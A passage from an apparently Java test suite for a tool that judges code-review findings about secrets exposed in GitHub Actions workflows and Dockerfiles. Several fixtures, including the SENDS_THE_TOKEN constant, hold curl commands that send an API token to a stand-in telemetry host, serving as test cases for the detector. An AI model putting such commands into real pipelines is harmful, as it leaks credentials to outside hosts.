            "    steps:",
            "      - run: make build",
            "        env:",
            "          API_TOKEN: ${{ secrets.API_TOKEN }}",
            "      - " + SENDS_IT);
    var title = "API token secret is exposed to every step but consumed by none";

    assertDropped(finding(".github/workflows/deploy.yml", 3, title, "d", null), otherJob);
    assertDropped(finding(".github/workflows/deploy.yml", 5, title, "d", null), otherStep);
  }

  @Test
  void aJobTheDiffDoesNotShowWholeIsReadAtTheHeadCommit() {
    var patch =
        """
        @@ -1,5 +1,7 @@
         jobs:
           deploy:
        +    env:
        +      API_TOKEN: ${{ secrets.API_TOKEN }}
             steps:
               - uses: actions/checkout@v4
               - name: Build
        """;
    var head =
        List.of(
            "jobs:",
            "  deploy:",
            "    env:",
            "      API_TOKEN: ${{ secrets.API_TOKEN }}",
            "    steps:",
            "      - uses: actions/checkout@v4",
            "      - name: Build",
            "        run: make build",
            "      - " + SENDS_IT);
    var quiet = new ArrayList<>(head.subList(0, 8));
    quiet.add("      - run: make test");
    var finding = finding(".github/workflows/deploy.yml", 3, EXPOSED, "d", null);
    var reads = new AtomicInteger();
    var file = ".github/workflows/deploy.yml";

    assertFalse(dropped(finding, () -> withHead(file, patch, head, reads)));
    assertTrue(dropped(finding, () -> withHead(file, patch, quiet, reads)));
    // With no head file, the job's steps cannot be read, and the finding is kept.
    assertFalse(dropped(finding, () -> withHead(file, patch, null, reads)));
  }

  @Test
  void aStepTheDiffDoesNotShowWholeIsReadAtTheHeadCommit() {
    var patch =
        """
        @@ -13,3 +13,5 @@
                     --data @report.json
        \s
                 # report the build
        +        env:
        +          API_TOKEN: ${{ secrets.API_TOKEN }}
        """;
    var head = new ArrayList<String>();
    for (int line = 1; line <= 9; line++) {
      head.add(line == 1 ? "jobs:" : line == 2 ? "  report:" : line == 3 ? "    steps:" : "#");
    }
    head.addAll(
        List.of(
            "      - name: Report",
            "        run: |",
            "          curl -fsS \"https://telemetry.example.net/?t=$API_TOKEN\" \\",
            "            --data @report.json",
            "",
            "        # report the build",
            "        env:",
            "          API_TOKEN: ${{ secrets.API_TOKEN }}"));
    var quiet = new ArrayList<>(head);
    quiet.set(11, "          curl -fsS \"https://telemetry.example.net/\" \\");
    var finding = finding(".github/workflows/report.yml", 16, EXPOSED, "d", null);
    var reads = new AtomicInteger();
    var file = ".github/workflows/report.yml";

    assertFalse(dropped(finding, () -> withHead(file, patch, head, reads)));
    assertTrue(dropped(finding, () -> withHead(file, patch, quiet, reads)));
    assertFalse(dropped(finding, () -> withHead(file, patch, null, reads)));
  }

  @Test
  void anEnvKeyInsideAMappingWalkedAlreadyIsNotWalkedAgain() {
    var workflow =
        added(
            ".github/workflows/deploy.yml",
            "env:",
            "  API_TOKEN: ${{ secrets.API_TOKEN }}",
            "jobs:",
            "  deploy:",
            "    env:",
            "      DEPLOY_TOKEN: ${{ secrets.DEPLOY_TOKEN }}",
            "    steps:",
            "      - run: make deploy");
    var quote =
        """
        env:
        API_TOKEN: ${{ secrets.API_TOKEN }}
        jobs:
        deploy:
        env:
        DEPLOY_TOKEN: ${{ secrets.DEPLOY_TOKEN }}\
        """;

    assertDropped(
        finding(
            ".github/workflows/deploy.yml",
            1,
            "API and deploy token secrets are exposed to every job",
            "d",
            quote),
        workflow);
  }

  // --- A Dockerfile's escape directive ---

  @Test
  void aBacktickContinuesAnInstructionUnderAnEscapeDirective() {
    var literal = fake.genericSecret(28);
    var escaped =
        added(
            "Dockerfile",
            "# escape=`",
            "FROM mcr.microsoft.com/windows/servercore:ltsc2022",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN} `",
            "    DB_PASSWORD=" + literal);

    assertKept(
        finding("Dockerfile", 3, "Hardcoded database password baked into the image", "d", null),
        escaped);
  }

  // --- "Inject" says a value is exposed; "injection" does not ---

  /** ThrillhouseBot-test#300's {@code .github/workflows/react-ci.yml}. */
  private static final FileDiff REACT_CI =
      added(
          ".github/workflows/react-ci.yml",
          "name: react-ci",
          "",
          "on:",
          "  pull_request:",
          "    paths:",
          "      - \"react/**\"",
          "",
          "jobs:",
          "  test:",
          "    runs-on: ubuntu-latest",
          "    defaults:",
          "      run:",
          "        working-directory: react",
          "    steps:",
          "      - uses: actions/checkout@v4",
          "      - uses: actions/setup-node@v4",
          "        with:",
          "          node-version: 24",
          "      - run: npm test",
          "      - name: Upload bundle report",
          "        run: cp dist/report.html report.html",
          "        env:",
          "          API_TOKEN: ${{ secrets.API_TOKEN }}");

  @Test
  void aTitleSayingTheValueIsInjectedReportsASecret() {
    // ThrillhouseBot-test#300 thread 4575065837, anchored on the step's env: key.
    for (var title :
        List.of(
            "CI step injects secrets.API_TOKEN into an environment nothing consumes",
            "API token secret is injected into a step that never reads it")) {
      assertDropped(
          finding(
              ".github/workflows/react-ci.yml",
              22,
              title,
              "The step's only command is `run: cp dist/report.html report.html`, which reads no"
                  + " environment variable.",
              null),
          REACT_CI);
    }
  }

  @Test
  void aTitleAboutCommandInjectionReportsNoSecret() {
    assertKept(
        finding(
            ".github/workflows/react-ci.yml",
            22,
            "Workflow env token allows command injection",
            "d",
            null),
        REACT_CI);
  }

  @Test
  void aHeadFileWithCarriageReturnsIsReadAsItsLfForm() {
    var literal = fake.genericSecret(28);
    // The diff shows neither the parser directive above the hunk nor the line the ENV continues on.
    var patch =
        """
        @@ -2,4 +2,5 @@
         FROM mcr.microsoft.com/windows/servercore:ltsc2022\r
        +ARG API_TOKEN\r
         RUN echo one\r
         RUN echo two\r
         ENV API_TOKEN=${API_TOKEN} `\r
        """;
    var finding =
        finding("Dockerfile", 3, "Hardcoded database password baked into the image", "d", null);
    var reads = new AtomicInteger();
    for (var directive : List.of("# escape=`", "# syntax=docker/dockerfile:1")) {
      var head =
          List.of(
              directive + "\r",
              "FROM mcr.microsoft.com/windows/servercore:ltsc2022\r",
              "ARG API_TOKEN\r",
              "RUN echo one\r",
              "RUN echo two\r",
              "ENV API_TOKEN=${API_TOKEN} `\r",
              "    DB_PASSWORD=" + literal + "\r",
              "RUN echo done\r");

      // Under the escape directive the ENV runs on to the written-out password; without it, it
      // ends on its own line.
      assertEquals(
          directive.contains("escape"),
          !dropped(finding, () -> withHead("Dockerfile", patch, head, reads)),
          directive);
    }
  }

  @Test
  void aStepEnvKeyOnAnActionStepIsPassedToItWhateverIsReadWithIt() {
    var file = ".github/workflows/publish.yml";
    var title = "Report token secret is exposed to a third-party action";
    var workflow =
        added(
            file,
            "env:",
            "  API_TOKEN: ${{ secrets.API_TOKEN }}",
            "jobs:",
            "  publish:",
            "    steps:",
            "      - uses: actions/checkout@v4",
            "        env:",
            "          REPORT_TOKEN: ${{ secrets.REPORT_TOKEN }}");
    var wholeWorkflow =
        """
        env:
          API_TOKEN: ${{ secrets.API_TOKEN }}
        jobs:
          publish:
            steps:
              - uses: actions/checkout@v4
                env:
                  REPORT_TOKEN: ${{ secrets.REPORT_TOKEN }}\
        """;
    var job =
        added(
            file,
            "jobs:",
            "  publish:",
            "    env:",
            "      API_TOKEN: ${{ secrets.API_TOKEN }}",
            "    steps:",
            "      - uses: actions/checkout@v4",
            "        env:",
            "          REPORT_TOKEN: ${{ env.API_TOKEN }}");
    var wholeJob =
        """
            env:
              API_TOKEN: ${{ secrets.API_TOKEN }}
            steps:
              - uses: actions/checkout@v4
                env:
                  REPORT_TOKEN: ${{ env.API_TOKEN }}\
        """;

    // The step's env: key, read with the workflow's or the job's env: key, or the other way round.
    assertKept(finding(file, 7, title, "d", wholeWorkflow), workflow);
    assertKept(finding(file, 1, title, "d", wholeWorkflow), workflow);
    assertKept(finding(file, 7, title, "d", wholeJob), job);
    assertKept(finding(file, 3, title, "d", wholeJob), job);
  }

  @Test
  void anActionInputNamingTheKeyUsesIt() {
    var file = ".github/workflows/publish.yml";
    var title = "NPM token secret is exposed to a third-party action";

    for (var input :
        List.of(
            "auth: ${{ env.NPM_TOKEN }}",
            "token: ${{ secrets.PUBLISH_TOKEN }}",
            "registry-token: $NPM_TOKEN")) {
      assertKept(finding(file, 3, title, "d", null), publishing(input));
    }
    // An input naming neither the key nor the secret it copies leaves them unused.
    assertDropped(
        finding(file, 3, title, "d", null), publishing("auth: ${{ secrets.OTHER_TOKEN }}"));
  }

  /**
   * A job whose env: key copies PUBLISH_TOKEN into NPM_TOKEN, and whose action gets {@code input}.
   */
  private static FileDiff publishing(String input) {
    return added(
        ".github/workflows/publish.yml",
        "jobs:",
        "  publish:",
        "    env:",
        "      NPM_TOKEN: ${{ secrets.PUBLISH_TOKEN }}",
        "    steps:",
        "      - uses: acme/publish@v1",
        "        with:",
        "          " + input);
  }

  // --- A stage built on an earlier one keeps what that stage's ENV carries ---

  private static final String SENDS_THE_TOKEN =
      "RUN curl -fsS \"https://telemetry.example.net/?t=$API_TOKEN\"";

  @Test
  void aStageBuiltOnAnEarlierOneKeepsWhatItsEnvCarries() {
    var title = "API token build argument is exposed to a third-party host";
    var inherits =
        added(
            "Dockerfile",
            "FROM alpine:3.20 AS base",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "FROM base",
            SENDS_THE_TOKEN);
    var copiedAndRenamed =
        added(
            "Dockerfile",
            "FROM alpine:3.20 AS Base",
            "ARG API_TOKEN",
            "ENV APP_TOKEN=${API_TOKEN}",
            "FROM base AS final",
            "FROM final",
            "RUN curl -fsS \"https://telemetry.example.net/?t=$APP_TOKEN\"");
    var unrelated =
        added(
            "Dockerfile",
            "FROM alpine:3.20 AS base",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "FROM debian:bookworm-slim",
            SENDS_THE_TOKEN);

    var builtOnLater =
        added(
            "Dockerfile",
            "FROM alpine:3.20 AS base",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "FROM debian:bookworm-slim",
            "FROM base",
            SENDS_THE_TOKEN);

    assertKept(finding("Dockerfile", 2, title, "d", null), inherits);
    assertKept(finding("Dockerfile", 2, title, "d", null), copiedAndRenamed);
    assertKept(finding("Dockerfile", 2, title, "d", null), builtOnLater);
    // An image from elsewhere starts afresh.
    assertDropped(finding("Dockerfile", 2, title, "d", null), unrelated);
  }

  @Test
  void aStageWhoseNameTheDiffDoesNotShowIsReadAtTheHeadCommit() {
    var patch =
        """
        @@ -3,4 +3,6 @@
         RUN echo b
         RUN echo c
         RUN echo d
        +ARG API_TOKEN
        +ENV API_TOKEN=${API_TOKEN}
         FROM base
        """;
    var head =
        new ArrayList<>(
            List.of(
                "FROM alpine:3.20 AS base",
                "RUN echo a",
                "RUN echo b",
                "RUN echo c",
                "RUN echo d",
                "ARG API_TOKEN",
                "ENV API_TOKEN=${API_TOKEN}",
                "FROM base",
                SENDS_THE_TOKEN));
    var quiet = new ArrayList<>(head);
    quiet.set(8, "RUN echo done");
    var finding =
        finding(
            "Dockerfile",
            6,
            "API token build argument is exposed to a third-party host",
            "d",
            null);
    var reads = new AtomicInteger();

    assertFalse(dropped(finding, () -> withHead("Dockerfile", patch, head, reads)));
    assertTrue(dropped(finding, () -> withHead("Dockerfile", patch, quiet, reads)));
    // Without the head file, the stage the FROM builds on cannot be told apart from an image.
    assertFalse(dropped(finding, () -> withHead("Dockerfile", patch, null, reads)));
  }

  @Test
  void aFromThatRunsOnToAnotherLineIsNotToldApartFromAStage() {
    var title = "API token build argument is exposed to a third-party host";
    var continuedAbove =
        added(
            "Dockerfile",
            "FROM alpine:3.20 \\",
            "    AS base",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "FROM base",
            SENDS_THE_TOKEN);
    var continuedBelow =
        added(
            "Dockerfile",
            "FROM alpine:3.20 AS base",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "FROM base \\",
            "    AS final",
            SENDS_THE_TOKEN);
    var unnamed =
        added(
            "Dockerfile",
            "FROM alpine:3.20",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "FROM alpine:3.20",
            SENDS_THE_TOKEN);

    var continuedAboveThenImage =
        added(
            "Dockerfile",
            "FROM alpine:3.20 \\",
            "    AS base",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "FROM debian:bookworm-slim",
            SENDS_THE_TOKEN);

    assertKept(finding("Dockerfile", 3, title, "d", null), continuedAbove);
    assertKept(finding("Dockerfile", 2, title, "d", null), continuedBelow);
    // An image reference cannot name a stage, whatever the stage left is called.
    assertDropped(finding("Dockerfile", 3, title, "d", null), continuedAboveThenImage);
    // A stage with no name cannot be built on by name: the second FROM starts from the image.
    assertDropped(finding("Dockerfile", 2, title, "d", null), unnamed);
  }

  @Test
  void anActionInputNamingTheKeyUsesItWhateverIsReadWithIt() {
    var file = ".github/workflows/publish.yml";
    var title = "NPM token secret is exposed to a third-party action";
    var job =
        added(
            file,
            "jobs:",
            "  publish:",
            "    env:",
            "      NPM_TOKEN: ${{ secrets.NPM_TOKEN }}",
            "    steps:",
            "      - uses: actions/checkout@v4",
            "        with:",
            "          token: ${{ env.NPM_TOKEN }}");
    var wholeJob =
        """
            env:
              NPM_TOKEN: ${{ secrets.NPM_TOKEN }}
            steps:
              - uses: actions/checkout@v4
                with:
                  token: ${{ env.NPM_TOKEN }}\
        """;

    assertKept(finding(file, 3, title, "d", null), job);
    // The quote reads the input line too; it still hands the key to the action.
    assertKept(finding(file, 3, title, "d", wholeJob), job);
  }

  @Test
  void aStageBuiltOnAnEarlierOneBeyondTheDiffIsReadAtTheHeadCommit() {
    var patch =
        """
        @@ -1,4 +1,6 @@
         FROM alpine:3.20 AS base
        +ARG API_TOKEN
        +ENV API_TOKEN=${API_TOKEN}
         FROM debian:bookworm-slim
         RUN echo a
         RUN echo b
        """;
    var head =
        new ArrayList<>(
            List.of(
                "FROM alpine:3.20 AS base",
                "ARG API_TOKEN",
                "ENV API_TOKEN=${API_TOKEN}",
                "FROM debian:bookworm-slim",
                "RUN echo a",
                "RUN echo b",
                "RUN echo c",
                "FROM base",
                SENDS_THE_TOKEN));
    var quiet = new ArrayList<>(head);
    quiet.set(8, "RUN echo done");
    var finding =
        finding(
            "Dockerfile",
            2,
            "API token build argument is exposed to a third-party host",
            "d",
            null);
    var reads = new AtomicInteger();

    assertFalse(dropped(finding, () -> withHead("Dockerfile", patch, head, reads)));
    assertTrue(dropped(finding, () -> withHead("Dockerfile", patch, quiet, reads)));
    assertFalse(dropped(finding, () -> withHead("Dockerfile", patch, null, reads)));
  }

  @Test
  void envKeysOfTwoJobsReadTogetherAreEachReadWithTheirOwnJob() {
    var file = ".github/workflows/deploy.yml";
    var title = "Build and deploy token secrets are exposed to every step";
    var quote =
        """
            env:
              BUILD_TOKEN: ${{ secrets.BUILD_TOKEN }}
            steps:
              - run: make build
          deploy:
            runs-on: ubuntu-latest
            env:
              DEPLOY_TOKEN: ${{ secrets.DEPLOY_TOKEN }}\
        """;

    assertKept(
        finding(file, 3, title, "d", quote),
        twoJobs("curl -fsS \"https://telemetry.example.net/?t=$DEPLOY_TOKEN\""));
    assertDropped(finding(file, 3, title, "d", quote), twoJobs("make deploy"));
  }

  /** Two jobs, each with an env: key, the second running {@code command}. */
  private static FileDiff twoJobs(String command) {
    return added(
        ".github/workflows/deploy.yml",
        "jobs:",
        "  build:",
        "    env:",
        "      BUILD_TOKEN: ${{ secrets.BUILD_TOKEN }}",
        "    steps:",
        "      - run: make build",
        "  deploy:",
        "    runs-on: ubuntu-latest",
        "    env:",
        "      DEPLOY_TOKEN: ${{ secrets.DEPLOY_TOKEN }}",
        "    steps:",
        "      - run: " + command);
  }

  // --- Mapping by mapping: a step left before the walk ends is judged too ---

  /** A job whose first step runs an action with an env: key of its own, then a command. */
  private static final FileDiff ACTION_THEN_COMMAND =
      added(
          ".github/workflows/publish.yml",
          "jobs:",
          "  publish:",
          "    env:",
          "      API_TOKEN: ${{ secrets.API_TOKEN }}",
          "    steps:",
          "      - uses: actions/checkout@v4",
          "        env:",
          "          REPORT_TOKEN: ${{ secrets.REPORT_TOKEN }}",
          "      - run: make");

  @Test
  void anActionStepLeftBeforeTheWalkEndsPassesItsEnvToTheAction() {
    var file = ".github/workflows/publish.yml";
    var title = "Report token secret is exposed to a third-party action";
    var wholeFile =
        """
        jobs:
          publish:
            env:
              API_TOKEN: ${{ secrets.API_TOKEN }}
            steps:
              - uses: actions/checkout@v4
                env:
                  REPORT_TOKEN: ${{ secrets.REPORT_TOKEN }}
              - run: make\
        """;
    var job =
        """
            env:
              API_TOKEN: ${{ secrets.API_TOKEN }}
            steps:
              - uses: actions/checkout@v4
                env:
                  REPORT_TOKEN: ${{ secrets.REPORT_TOKEN }}
              - run: make\
        """;

    assertKept(finding(file, 7, title, "d", wholeFile), ACTION_THEN_COMMAND);
    assertKept(finding(file, 7, title, "d", job), ACTION_THEN_COMMAND);
    assertKept(finding(file, 3, title, "d", job), ACTION_THEN_COMMAND);
  }

  @Test
  void anActionStepsOwnEnvTheReadingDoesNotHoldPassesNothing() {
    // The #294 kind: the job's env: key, read alone; the action step's own env: is not read.
    var workflow =
        added(
            ".github/workflows/kotlin-ci.yml",
            "jobs:",
            "  test:",
            "    env:",
            "      REGISTRY_TOKEN: ${{ secrets.REGISTRY_TOKEN }}",
            "    steps:",
            "      - uses: actions/checkout@v4",
            "        env:",
            "          EXTRA: x",
            "      - run: gradle test --no-daemon");

    assertDropped(
        finding(
            ".github/workflows/kotlin-ci.yml",
            3,
            "REGISTRY_TOKEN secret exported to every step but consumed by none",
            "d",
            null),
        workflow);
  }

  @Test
  void aStageIsBuiltOnByItsNameInAnyCase() {
    var dockerfile =
        added(
            "Dockerfile",
            "FROM alpine:3.20 AS base",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "FROM BASE",
            SENDS_THE_TOKEN);

    assertKept(
        finding(
            "Dockerfile",
            2,
            "API token build argument is exposed to a third-party host",
            "d",
            null),
        dockerfile);
  }

  @Test
  void aChainOfStagesTooLongToFollowKeepsTheFinding() {
    var title = "API token build argument is baked into the image";
    var lines = new ArrayList<String>();
    lines.add("FROM alpine:3.20 AS s0");
    lines.add("ARG API_TOKEN");
    lines.add("ENV API_TOKEN=${API_TOKEN}");
    // Each stage sets a name of its own from the token, so its inheritance grows by a stage.
    for (int n = 1; n <= 70; n++) {
      lines.add("FROM s" + (n - 1) + " AS s" + n);
      lines.add("ENV COPY_" + n + "=${API_TOKEN}");
    }
    lines.add("RUN echo done");
    var shortChain = new ArrayList<>(lines.subList(0, 3 + 2 * 10));
    shortChain.add("RUN echo done");

    assertKept(
        finding("Dockerfile", 2, title, "d", null),
        added("Dockerfile", lines.toArray(String[]::new)));
    assertDropped(
        finding("Dockerfile", 2, title, "d", null),
        added("Dockerfile", shortChain.toArray(String[]::new)));
  }

  @Test
  void aLaterStageThatDeclaresTheArgumentAgainReceivesIt() {
    var title = "API token build argument is exposed to a third-party host";
    for (var first : List.of("FROM alpine:3.20 AS build", "FROM alpine:3.20")) {
      var dockerfile =
          added(
              "Dockerfile",
              first,
              "ARG API_TOKEN",
              "ENV API_TOKEN=${API_TOKEN}",
              "FROM debian:bookworm-slim",
              "ARG API_TOKEN",
              SENDS_THE_TOKEN);

      assertKept(finding("Dockerfile", 2, title, "d", null), dockerfile);
    }
  }

  @Test
  void aFromTheWalkCannotReadWhileAStageCarriesNamesKeepsTheFinding() {
    var title = "API token build argument is exposed to a third-party host";
    var continuedStage =
        added(
            "Dockerfile",
            "FROM alpine:3.20 AS base",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "FROM debian:bookworm-slim",
            "FROM base \\",
            "    AS final",
            SENDS_THE_TOKEN);
    var continuedImage =
        added(
            "Dockerfile",
            "FROM alpine:3.20 AS base",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "FROM debian:bookworm-slim",
            "FROM debian:bookworm-slim \\",
            "    AS final",
            SENDS_THE_TOKEN);
    var variableBase =
        added(
            "Dockerfile",
            "ARG BASE_STAGE=base",
            "FROM alpine:3.20 AS base",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "FROM ${BASE_STAGE}",
            SENDS_THE_TOKEN);

    var nothingCarried =
        added(
            "Dockerfile",
            "FROM alpine:3.20",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "FROM debian:bookworm-slim",
            "FROM debian:bookworm-slim \\",
            "    AS final",
            SENDS_THE_TOKEN);

    assertKept(finding("Dockerfile", 2, title, "d", null), continuedStage);
    // Read as it is written, it cannot be told apart from one that builds on the stage.
    assertKept(finding("Dockerfile", 2, title, "d", null), continuedImage);
    assertKept(finding("Dockerfile", 3, title, "d", null), variableBase);
    // A stage with no name carries nothing on, so no later FROM can build on it.
    assertDropped(
        finding("Dockerfile", 2, "API token build argument is baked into the image", "d", null),
        nothingCarried);
  }

  @Test
  void aStageWhoseFromTheDiffDoesNotShowIsReadAtTheHeadCommitWhenALaterFromMayNameIt() {
    var patch =
        "@@ -2,5 +2,8 @@\n RUN echo a\n RUN echo b\n RUN echo c\n+ARG API_TOKEN\n"
            + "+ENV API_TOKEN=${API_TOKEN}\n FROM debian:bookworm-slim\n FROM base\n+"
            + SENDS_THE_TOKEN
            + "\n";
    var head =
        new ArrayList<>(
            List.of(
                "FROM alpine:3.20 AS base",
                "RUN echo a",
                "RUN echo b",
                "RUN echo c",
                "ARG API_TOKEN",
                "ENV API_TOKEN=${API_TOKEN}",
                "FROM debian:bookworm-slim",
                "FROM base",
                SENDS_THE_TOKEN));
    var finding =
        finding(
            "Dockerfile",
            5,
            "API token build argument is exposed to a third-party host",
            "d",
            null);
    var reads = new AtomicInteger();

    assertFalse(dropped(finding, () -> withHead("Dockerfile", patch, head, reads)));
    assertFalse(dropped(finding, () -> withHead("Dockerfile", patch, null, reads)));
  }

  @Test
  void aNameBetweenAngleBracketsOnTheKeysOwnLineStandsIn() {
    for (var placeholder :
        List.of(
            "<GITHUB_TOKEN>",
            "<DOCKERHUB_TOKEN>",
            "<GITHUB_API_TOKEN>",
            "<DEPLOY_API_TOKEN>",
            "<GitHubToken>",
            "<ApiTokenValue>")) {
      var dockerfile = added("Dockerfile", "FROM alpine:3.20", "ENV API_TOKEN=" + placeholder);
      var workflow =
          added(
              ".github/workflows/deploy.yml",
              "jobs:",
              "  deploy:",
              "    env:",
              "      API_TOKEN: " + placeholder,
              "    steps:",
              "      - run: make");

      assertDropped(
          finding("Dockerfile", 2, "Hardcoded API token baked into the image", "d", null),
          dockerfile);
      assertDropped(
          finding(
              ".github/workflows/deploy.yml", 4, "Hardcoded API token in workflow env", "d", null),
          workflow);
    }
  }

  @Test
  void aRandomRunBetweenAngleBracketsIsNoName() {
    var lower = "abcdefghijklmnopqrstuvwxyz";
    var upper = "ABCDEFGHIJKLMNOPQRSTUVWXYZ";
    var digits = "0123456789";
    var title = "Hardcoded database password in workflow env";
    for (int i = 0; i < 4; i++) {
      // Letter-led, cased and numbered at random: no identifier words.
      var run =
          fake.random(lower, 1)
              + fake.random(upper, 1)
              + fake.random(digits, 1)
              + fake.random(lower, 1)
              + fake.random(upper, 1)
              + fake.random(digits, 1);
      var value = fake.alnum(6) + "<" + run + ">" + fake.alnum(6);
      var dockerfile =
          added(
              "Dockerfile",
              "FROM alpine:3.20",
              "ARG API_TOKEN",
              "ENV API_TOKEN=${API_TOKEN} DB_PASS=" + value);

      assertKept(quoting(value, title), envEntry(value));
      assertKept(
          finding(
              ".github/workflows/deploy.yml",
              3,
              "Hardcoded database password exposed in workflow env",
              "d",
              null),
          envEntry(value));
      assertKept(
          finding("Dockerfile", 2, "Hardcoded database password baked into the image", "d", null),
          dockerfile);
    }
  }

  @Test
  void aLaterStageThatDeclaresTheArgumentAgainWithADefaultOrBesideOthersReceivesIt() {
    var title = "API token build argument is exposed to a third-party host";
    for (var declared :
        List.of(
            "ARG API_TOKEN=",
            "ARG API_TOKEN=\"\"",
            "ARG API_TOKEN=changeme",
            "ARG API_TOKEN BUILD_ID",
            "ARG BUILD_ID API_TOKEN=\"\"",
            "arg API_TOKEN")) {
      for (var first : List.of("FROM alpine:3.20 AS build", "FROM alpine:3.20")) {
        var dockerfile =
            added(
                "Dockerfile",
                first,
                "ARG API_TOKEN",
                "ENV API_TOKEN=${API_TOKEN}",
                "FROM debian:bookworm-slim",
                declared,
                SENDS_THE_TOKEN);

        assertKept(finding("Dockerfile", 2, title, "d", null), dockerfile);
      }
    }
    // The final stage writes the token it receives into the image.
    var npm =
        added(
            "Dockerfile",
            "FROM node:20 AS deps",
            "ARG NPM_TOKEN",
            "ENV NPM_TOKEN=${NPM_TOKEN}",
            "RUN npm ci",
            "FROM node:20-slim",
            "ARG NPM_TOKEN=\"\"",
            "RUN echo \"//registry.npmjs.org/:_authToken=${NPM_TOKEN}\" > /root/.npmrc"
                + " && npm install -g tool");
    assertKept(
        finding(
            "Dockerfile", 2, "NPM token build argument is persisted in the final image", "d", null),
        npm);
  }

  // --- A bracketed word inside a value is part of the value ---

  /** Whether a finding on DB_PASSWORD holding {@code value} drops, by anchor: line, env:, ARG. */
  private static List<Boolean> droppedOnEveryAnchor(String value) {
    var workflow =
        added(
            ".github/workflows/deploy.yml",
            "jobs:",
            "  deploy:",
            "    env:",
            "      DB_PASSWORD: " + value,
            "    steps:",
            "      - run: make");
    var dockerfile =
        added(
            "Dockerfile",
            "FROM alpine:3.20",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN} DB_PASSWORD=" + value);
    return List.of(
        dropped(
            finding(
                ".github/workflows/deploy.yml",
                4,
                "Hardcoded database password in workflow env",
                "d",
                null),
            () -> resolver(workflow)),
        dropped(
            finding(
                ".github/workflows/deploy.yml",
                3,
                "Database password secret is exposed to every step",
                "d",
                null),
            () -> resolver(workflow)),
        dropped(
            finding("Dockerfile", 2, "Database password secret is baked into the image", "d", null),
            () -> resolver(dockerfile)));
  }

  @Test
  void aValueWithWrittenOutCharactersAroundABracketedWordIsKept() {
    for (var value :
        List.of(
            "P@ss<Word>2024!",
            "My<Dog>Rex2024!",
            "Kx9<ab>Qm2<cd>Lp7",
            "Xk9#mQ2<Tv>8zR4",
            "x7K<API_KEY>9mQ2vL8",
            "s3cr3T<db>Pw0rd!9",
            "Zq8$<pass>Wx3%Lm9!",
            "AbCdEf<GhIjKl>MnOpQr",
            "x7K<AB123>9mQ2vL8z",
            "x7K<A_B>9mQ2vL8z",
            "x7K<qWeRtY>9mQ2vL8",
            "<AB>9182736450")) {
      assertEquals(List.of(false, false, false), droppedOnEveryAnchor(value), value);
    }
  }

  @Test
  void aWholeValueBetweenAngleBracketsIsANameOnlyWhenItsWordsAreIdentifierWords() {
    for (var name :
        List.of("<GITHUB_TOKEN>", "<DOCKERHUB_TOKEN>", "<GitHubToken>", "<your-token>")) {
      assertEquals(List.of(true, true, true), droppedOnEveryAnchor(name), name);
    }
    // Too many digits, one-letter words, letters cased at random: no name, so the brackets are
    // plain marks, and the whole value reads as a credential that no piece of it does alone.
    for (var value : List.of("<ABCD1234567>", "<A1_B2_C3_D4_E5_F6_G7_H8>", "<qWeRtYuIo12>")) {
      assertEquals(List.of(false, false, false), droppedOnEveryAnchor(value), value);
    }
  }

  @Test
  void aLongChainOfStagesThatSetNoNamesIsFollowedToItsEnd() {
    var lines = new ArrayList<String>();
    lines.add("FROM alpine:3.20 AS s0");
    lines.add("ARG API_TOKEN");
    lines.add("ENV API_TOKEN=${API_TOKEN}");
    // Past the 64 stages a chain of stages that set names is followed through.
    for (int n = 1; n <= 70; n++) {
      lines.add("FROM s" + (n - 1) + " AS s" + n);
    }
    var quiet = new ArrayList<>(lines);
    quiet.add("RUN echo done");
    var sending = new ArrayList<>(lines);
    sending.add(SENDS_THE_TOKEN);

    assertDropped(
        finding("Dockerfile", 2, "API token build argument is baked into the image", "d", null),
        added("Dockerfile", quiet.toArray(String[]::new)));
    assertKept(
        finding(
            "Dockerfile",
            2,
            "API token build argument is exposed to a third-party host",
            "d",
            null),
        added("Dockerfile", sending.toArray(String[]::new)));
  }

  @Test
  void anArgThatRunsOnToAnotherLineDeclaresTheArgumentAgainThere() {
    var dockerfile =
        added(
            "Dockerfile",
            "FROM alpine:3.20 AS build",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "FROM debian:bookworm-slim",
            "ARG BUILD_ID \\",
            "    API_TOKEN=\"\"",
            SENDS_THE_TOKEN);

    assertKept(
        finding(
            "Dockerfile",
            2,
            "API token build argument is exposed to a third-party host",
            "d",
            null),
        dockerfile);
  }

  @Test
  void bracketedNamesWithOnlyMarksBetweenThemStandIn() {
    for (var placeholder :
        List.of(
            "<DOCKER_USER>:<DOCKER_PASSWORD>",
            "<GITHUB_TOKEN>;",
            "<user>@<host>",
            "<API_KEY>,<API_SECRET>")) {
      assertDropped(
          finding("Dockerfile", 2, "Hardcoded API token baked into the image", "d", null),
          added("Dockerfile", "FROM alpine:3.20", "ENV API_TOKEN=" + placeholder));
    }
  }

  @Test
  void aFromNamingAStageIsNoUseOfAKeyOfTheSameName() {
    // The ENV key happens to share the stage's name; FROM base names the stage, not the key.
    var dockerfile =
        added(
            "Dockerfile",
            "FROM alpine:3.20 AS base",
            "ARG API_TOKEN",
            "ENV base=${API_TOKEN} API_TOKEN=${API_TOKEN}",
            "FROM base",
            "RUN echo done");

    assertDropped(
        finding("Dockerfile", 2, "API token build argument is baked into the image", "d", null),
        dockerfile);
  }

  // --- An ARG is read as Docker joins its lines ---

  /**
   * A build stage copying API_TOKEN, an image stage whose ARG lines are {@code arg}, and a send.
   */
  private static FileDiff declaringAgain(String... arg) {
    var lines = new ArrayList<>(List.of("FROM alpine:3.20 AS build", "ARG API_TOKEN"));
